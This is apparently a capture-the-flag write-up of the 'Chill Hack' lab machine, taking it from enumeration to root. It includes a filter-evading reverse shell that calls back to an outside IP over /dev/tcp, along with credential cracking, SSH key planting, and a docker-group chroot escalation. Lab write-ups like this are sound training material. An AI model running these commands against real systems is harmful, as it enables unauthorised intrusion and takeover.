### 1. Enumeration

#### Port Scan

I started by using my custom tool **Scapot** to enumerate the open ports on the target machine.

```
scapot -t 10.67.181.47 -m full -b --threads 1000
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill.png" style="max-width:100%; border-radius:8px;">

Three open ports were identified:

| Port | Service | Version |
|---|---|---|
| 21 | FTP | vsFTPd 3.0.5 |
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 80 | HTTP | Apache 2.4.41 (Ubuntu) |

We then ran Nmap NSE scripts for a deeper enumeration:

```
sudo nmap -Pn -n -p22,21,80 -sVC --min-rate 5000 -sS 10.67.181.47 -vvv
```

```
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 1001     1001           90 Oct 03  2020 note.txt
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Game Info
```

The most relevant finding is **anonymous FTP access**, which exposes a file named `note.txt`.

#### FTP Enumeration

We connected to the FTP service anonymously and downloaded `note.txt`:

```
ftp 10.67.181.47
ftp> get note.txt
```

The file contained the following message:

> *"Anurodh told me that there is some filtering on strings being put in the command."* — Apaar

This reveals two potential usernames (**Anurodh** and **Apaar**) and hints at a **command injection** vulnerability with some input filtering in place.

#### HTTP Enumeration

We enumerated the web application on port 80 looking for the command injection suggested by the note:

```
ffuf -ic -c -w /opt/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt:FUZZ -u http://10.67.181.47/FUZZ
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill2.png" style="max-width:100%; border-radius:8px;">

We discovered a directory named `/secret` that revealed a **command injection** vulnerability.

<img src="/budahacksecurity/uploads/md_images/chillhack/chill3.png" style="max-width:100%; border-radius:8px;">

### 2. Exploitation

#### Reverse Shell

An initial reverse shell payload failed — the application has input filtering (a WAF/blacklist) blocking it, matching the warning in `note.txt`.

<img src="/budahacksecurity/uploads/md_images/chillhack/chill4.png" style="max-width:100%; border-radius:8px;">

We bypassed the filter by **obfuscating** the `bash` keyword with backslashes between each character:

```bash
b\a\s\h -c 'exec b\a\s\h -i &>/dev/tcp/192.168.146.86/1234 <&1'
```

The filtering is signature-based rather than behavioral, so this evades it and lands a shell.

<img src="/budahacksecurity/uploads/md_images/chillhack/chill5.png" style="max-width:100%; border-radius:8px;">

### 3. Post-Exploitation

#### Target enumeration

Running `ss -tulnp`, we discovered an internal service listening on `127.0.0.1:9001`, not reachable from outside:

<img src="/budahacksecurity/uploads/md_images/chillhack/chill8.png" style="max-width:100%; border-radius:8px;">

We will later use SSH local port forwarding (`-L 9001:127.0.0.1:9001`) to tunnel this internal service to our machine.

Inspecting the web application's source files, we found hardcoded database credentials in `/var/www/files/index.php`:

```php
$con = new PDO("mysql:dbname=webportal;host=localhost","root","!@m+her00+@db");
```

Using them we connected to MySQL:

```bash
mysql -u root -p
```

Inside the `webportal` database we found a `users` table with two MD5 hashes:

| ID | Username | Hash (MD5) |
|---|---|---|
| 1 | Aurick (Anurodh) | `7e53614ced3640d5de23f111806cc4fd` |
| 2 | cullapaar (Apaar) | `686216240e5af30df0501e53c789a649` |

<img src="/budahacksecurity/uploads/md_images/chillhack/chill6.png" style="max-width:100%; border-radius:8px;">

CrackStation cracked both instantly:

| Username | Password |
|---|---|
| Aurick (Anurodh) | `masterpassword` |
| cullapaar (Apaar) | `dontaskdonttell` |

#### Moving to apaar

Running `sudo -l` as **www-data** shows we can run a script as **apaar** without a password:

```
(apaar : ALL) NOPASSWD: /home/apaar/.helpline.sh
```

The script executes the `$msg` variable directly as a system command:

```bash
#!/bin/bash
read -p "Enter the person whom you want to talk with: " person
read -p "Hello user! I am $person, Please enter your message: " msg
$msg 2>/dev/null
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill7.png" style="max-width:100%; border-radius:8px;">

We abuse it to write our SSH public key into apaar's `authorized_keys`:

```bash
ssh-keygen -f apaar
echo "ssh-ed25519 AAAA... bda@archlinux" > /home/apaar/.ssh/authorized_keys
```

Then we connect as apaar, tunneling the internal port 9001:

```bash
ssh -L 9001:127.0.0.1:9001 -i apaar apaar@10.64.147.121
```

Accessing the tunneled service at `http://127.0.0.1:9001/hacker.php` we find the hint:

> *"You have reached this far. Look in the dark! You will find your answer."*

#### Moving to anurodh

We download the image from the page and inspect it with **steghide**:

```bash
steghide info hacker-with-laptop_23-2147985341.jpg
```

A file `backup.zip` is embedded. `stegseek` finds the passphrase is empty, so we extract it with an empty password:

```bash
steghide extract -sf hacker-with-laptop_23-2147985341.jpg -p ""
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill10.png" style="max-width:100%; border-radius:8px;">

The zip is password-protected; we crack it with `zip2john` + John:

```bash
zip2john backup.zip > /tmp/hash.txt
john hash.txt --wordlist=/usr/share/dict/rockyou.txt
```

The password is `pass1word`. Inside, `source_code.php` reveals an admin password compared in Base64:

```php
if(base64_encode($password) == "IWQwbnRLbjB3bVlwQHNzdzByZA==")
```

Decoding it:

```bash
echo "IWQwbnRLbjB3bVlwQHNzdzByZA==" | base64 -d
```

Gives the password `!d0ntKn0wmYp@ssw0rd` for **Anurodh**.

#### Escalate to root

As **Anurodh**, `id` reveals membership in the **docker** group:

```bash
id
uid=1002(anurodh) gid=1002(anurodh) groups=1002(anurodh),999(docker)
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill11.png" style="max-width:100%; border-radius:8px;">

This is a well-known privilege escalation vector. We mount the host filesystem inside an Alpine container and spawn a root shell:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/bash
```

This granted us a **root shell** on the host machine, completing the Chill Hack machine.

<img src="/budahacksecurity/uploads/md_images/chillhack/chill12.png" style="max-width:100%; border-radius:8px;">
